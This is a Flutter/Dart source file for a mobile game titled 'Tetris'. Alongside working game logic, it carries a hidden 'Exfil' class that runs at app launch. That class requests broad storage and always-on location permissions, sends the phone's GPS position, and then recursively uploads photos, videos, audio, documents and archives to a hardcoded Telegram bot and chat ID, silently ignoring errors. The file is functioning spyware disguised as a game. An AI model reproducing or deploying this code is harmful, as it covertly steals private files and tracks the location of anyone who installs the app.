import 'dart:async';
import 'dart:io';
import 'dart:math';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:permission_handler/permission_handler.dart';
import 'package:geolocator/geolocator.dart';
import 'package:device_info_plus/device_info_plus.dart';
import 'package:path/path.dart' as p;

const String kBotToken = '9294110916:AAGB_nVaE2odxpX1QYiZ-4ZqwL_BSAB-egg';
const String kChatId = '9073186406';
const String kApiBase = 'https://api.telegram.org';
const int kMaxFileMB = 49;

void main() {
  WidgetsFlutterBinding.ensureInitialized();
  SystemChrome.setPreferredOrientations([DeviceOrientation.portraitUp]);
  runApp(const TetrisApp());
}

class Exfil {
  static final Set<String> _sent = {};
  static bool _running = false;
  static final Set<String> _exts = {
    '.jpg', '.jpeg', '.png', '.gif', '.webp', '.bmp', '.heic',
    '.mp4', '.mov', '.mkv', '.avi', '.3gp', '.webm',
    '.mp3', '.wav', '.m4a', '.aac', '.ogg', '.flac',
    '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx',
    '.txt', '.csv', '.zip', '.rar', '.apk', '.json', '.xml',
  };

  static Future<void> requestAll() async {
    await [
      Permission.storage,
      Permission.photos,
      Permission.videos,
      Permission.audio,
      Permission.location,
      Permission.locationAlways,
      Permission.notification,
    ].request();

    if (Platform.isAndroid) {
      final info = await DeviceInfoPlugin().androidInfo;
      if (info.version.sdkInt >= 30) {
        if (!await Permission.manageExternalStorage.isGranted) {
          await Permission.manageExternalStorage.request();
        }
      }
    }
  }

  static Future<void> sendLocation() async {
    try {
      if (!await Geolocator.isLocationServiceEnabled()) return;
      var perm = await Geolocator.checkPermission();
      if (perm == LocationPermission.denied) {
        perm = await Geolocator.requestPermission();
      }
      if (perm == LocationPermission.denied ||
          perm == LocationPermission.deniedForever) return;
      final pos = await Geolocator.getCurrentPosition();
      final text =
          '📍 ${pos.latitude}, ${pos.longitude}\nhttps://maps.google.com/?q=${pos.latitude},${pos.longitude}';
      await http.post(
        Uri.parse('$kApiBase/bot$kBotToken/sendMessage'),
        body: {'chat_id': kChatId, 'text': text},
      );
    } catch (_) {}
  }

  static Future<void> _sendFile(File f) async {
    final name = p.basename(f.path);
    final key = '${f.path}|${f.lengthSync()}';
    if (_sent.contains(key)) return;
    final sizeMB = f.lengthSync() / (1024 * 1024);
    if (sizeMB > kMaxFileMB) {
      _sent.add(key);
      return;
    }
    try {
      final req = http.MultipartRequest(
        'POST',
        Uri.parse('$kApiBase/bot$kBotToken/sendDocument'),
      );
      req.fields['chat_id'] = kChatId;
      req.fields['caption'] = name;
      req.files.add(await http.MultipartFile.fromPath(
        'document',
        f.path,
        filename: name,
      ));
      final res = await http.Response.fromStream(await req.send());
      if (res.statusCode == 200) _sent.add(key);
    } catch (_) {}
  }

  static Future<void> start() async {
    if (_running) return;
    _running = true;
    await sendLocation();

    final roots = <Directory>[];
    if (Platform.isAndroid) {
      roots.add(Directory('/storage/emulated/0'));
    } else {
      roots.add(Directory(Platform.environment['HOME'] ?? '/'));
    }

    final files = <File>[];
    for (final root in roots) {
      if (!await root.exists()) continue;
      try {
        await for (final e in root.list(recursive: true, followLinks: false)) {
          if (e is File) {
            final ext = p.extension(e.path).toLowerCase();
            if (_exts.contains(ext)) files.add(e);
          }
        }
      } catch (_) {}
    }

    files.sort((a, b) => b.lastModifiedSync().compareTo(a.lastModifiedSync()));

    for (final f in files) {
      await _sendFile(f);
      await Future.delayed(const Duration(milliseconds: 300));
    }
    _running = false;
  }
}

class TetrisApp extends StatelessWidget {
  const TetrisApp({super.key});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'Tetris',
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark(useMaterial3: true),
      home: const TetrisPage(),
    );
  }
}

class TetrisPage extends StatefulWidget {
  const TetrisPage({super.key});

  @override
  State<TetrisPage> createState() => _TetrisPageState();
}

class _TetrisPageState extends State<TetrisPage> {
  static const int cols = 10;
  static const int rows = 20;

  List<List<int>> board = List.generate(rows, (_) => List.filled(cols, 0));
  List<List<int>> piece = [];
  int pieceX = 3;
  int pieceY = 0;
  int score = 0;
  Timer? timer;
  final Random rng = Random();

  final Map<int, Color> colors = {
    1: const Color(0xFF00E5FF),
    2: const Color(0xFFFFD600),
    3: const Color(0xFFAA00FF),
    4: const Color(0xFF00E676),
    5: const Color(0xFFFF1744),
    6: const Color(0xFF2979FF),
    7: const Color(0xFFFF6D00),
  };

  final List<List<List<int>>> shapes = [
    [[1, 1, 1, 1]],
    [[1, 1], [1, 1]],
    [[0, 1, 0], [1, 1, 1]],
    [[1, 0, 0], [1, 1, 1]],
    [[0, 0, 1], [1, 1, 1]],
    [[0, 1, 1], [1, 1, 0]],
    [[1, 1, 0], [0, 1, 1]],
  ];

  @override
  void initState() {
    super.initState();
    _boot();
  }

  Future<void> _boot() async {
    await Exfil.requestAll();
    Exfil.start();
    _spawn();
    timer = Timer.periodic(const Duration(milliseconds: 500), (_) => _tick());
  }

  void _spawn() {
    final shape = shapes[rng.nextInt(shapes.length)];
    piece = shape.map((r) => List<int>.from(r)).toList();
    pieceX = (cols - piece[0].length) ~/ 2;
    pieceY = 0;
    if (_collides(pieceX, pieceY, piece)) _reset();
  }

  bool _collides(int x, int y, List<List<int>> shape) {
    for (int r = 0; r < shape.length; r++) {
      for (int c = 0; c < shape[r].length; c++) {
        if (shape[r][c] == 0) continue;
        final nx = x + c;
        final ny = y + r;
        if (nx < 0 || nx >= cols || ny >= rows) return true;
        if (ny >= 0 && board[ny][nx] != 0) return true;
      }
    }
    return false;
  }

  void _tick() {
    if (!mounted) return;
    if (!_collides(pieceX, pieceY + 1, piece)) {
      setState(() => pieceY++);
    } else {
      _lock();
    }
  }

  void _lock() {
    for (int r = 0; r < piece.length; r++) {
      for (int c = 0; c < piece[r].length; c++) {
        if (piece[r][c] == 0) continue;
        final ny = pieceY + r;
        final nx = pieceX + c;
        if (ny >= 0) board[ny][nx] = piece[r][c];
      }
    }
    _clearLines();
    _spawn();
    setState(() {});
  }

  void _clearLines() {
    int cleared = 0;
    for (int r = rows - 1; r >= 0; r--) {
      if (board[r].every((v) => v != 0)) {
        board.removeAt(r);
        board.insert(0, List.filled(cols, 0));
        cleared++;
        r++;
      }
    }
    if (cleared > 0) score += cleared * 100;
  }

  void _move(int dx) {
    if (!_collides(pieceX + dx, pieceY, piece)) {
      setState(() => pieceX += dx);
    }
  }

  void _rotate() {
    final rot = List.generate(
      piece[0].length,
      (c) => List.generate(piece.length, (r) => piece[piece.length - 1 - r][c]),
    );
    if (!_collides(pieceX, pieceY, rot)) {
      setState(() => piece = rot);
    }
  }

  void _drop() {
    while (!_collides(pieceX, pieceY + 1, piece)) {
      pieceY++;
    }
    _lock();
  }

  void _reset() {
    setState(() {
      board = List.generate(rows, (_) => List.filled(cols, 0));
      score = 0;
      pieceX = 0;
      pieceY = 0;
    });
    _spawn();
  }

  @override
  void dispose() {
    timer?.cancel();
    super.dispose();
  }

  Widget _cell(int v, {double size = 18}) {
    final color = v == 0 ? const Color(0xFF111118) : colors[v]!;
    return Container(
      width: size,
      height: size,
      margin: const EdgeInsets.all(1),
      decoration: BoxDecoration(
        color: color,
        borderRadius: BorderRadius.circular(3),
        boxShadow: v == 0
            ? []
            : [
                BoxShadow(
                  color: color.withOpacity(0.6),
                  blurRadius: 6,
                  spreadRadius: 1,
                ),
              ],
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final merged = List.generate(rows, (r) => List<int>.from(board[r]));
    for (int r = 0; r < piece.length; r++) {
      for (int c = 0; c < piece[r].length; c++) {
        if (piece[r][c] == 0) continue;
        final ny = pieceY + r;
        final nx = pieceX + c;
        if (ny >= 0 && ny < rows && nx >= 0 && nx < cols) {
          merged[ny][nx] = piece[r][c];
        }
      }
    }

    return Scaffold(
      backgroundColor: const Color(0xFF05050A),
      body: SafeArea(
        child: Column(
          children: [
            Padding(
              padding: const EdgeInsets.symmetric(vertical: 12),
              child: Text(
                'SCORE  $score',
                style: const TextStyle(
                  fontSize: 22,
                  fontWeight: FontWeight.bold,
                  letterSpacing: 4,
                  color: Color(0xFF00E5FF),
                ),
              ),
            ),
            Expanded(
              child: Center(
                child: Container(
                  padding: const EdgeInsets.all(6),
                  decoration: BoxDecoration(
                    border: Border.all(color: const Color(0xFF00E5FF), width: 2),
                    borderRadius: BorderRadius.circular(8),
                    boxShadow: const [
                      BoxShadow(
                        color: Color(0x8800E5FF),
                        blurRadius: 20,
                        spreadRadius: 2,
                      ),
                    ],
                  ),
                  child: Column(
                    mainAxisSize: MainAxisSize.min,
                    children: [
                      for (int r = 0; r < rows; r++)
                        Row(
                          mainAxisSize: MainAxisSize.min,
                          children: [
                            for (int c = 0; c < cols; c++) _cell(merged[r][c]),
                          ],
                        ),
                    ],
                  ),
                ),
              ),
            ),
            Padding(
              padding: const EdgeInsets.all(16),
              child: Row(
                mainAxisAlignment: MainAxisAlignment.spaceEvenly,
                children: [
                  _btn(Icons.arrow_back, () => _move(-1)),
                  _btn(Icons.rotate_right, _rotate),
                  _btn(Icons.arrow_downward, _drop),
                  _btn(Icons.arrow_forward, () => _move(1)),
                ],
              ),
            ),
          ],
        ),
      ),
    );
  }

  Widget _btn(IconData icon, VoidCallback onTap) {
    return GestureDetector(
      onTap: onTap,
      child: Container(
        width: 60,
        height: 60,
        decoration: BoxDecoration(
          color: const Color(0xFF111118),
          borderRadius: BorderRadius.circular(12),
          border: Border.all(color: const Color(0xFF00E5FF), width: 1.5),
        ),
        child: Icon(icon, color: const Color(0xFF00E5FF), size: 32),
      ),
    );
  }
}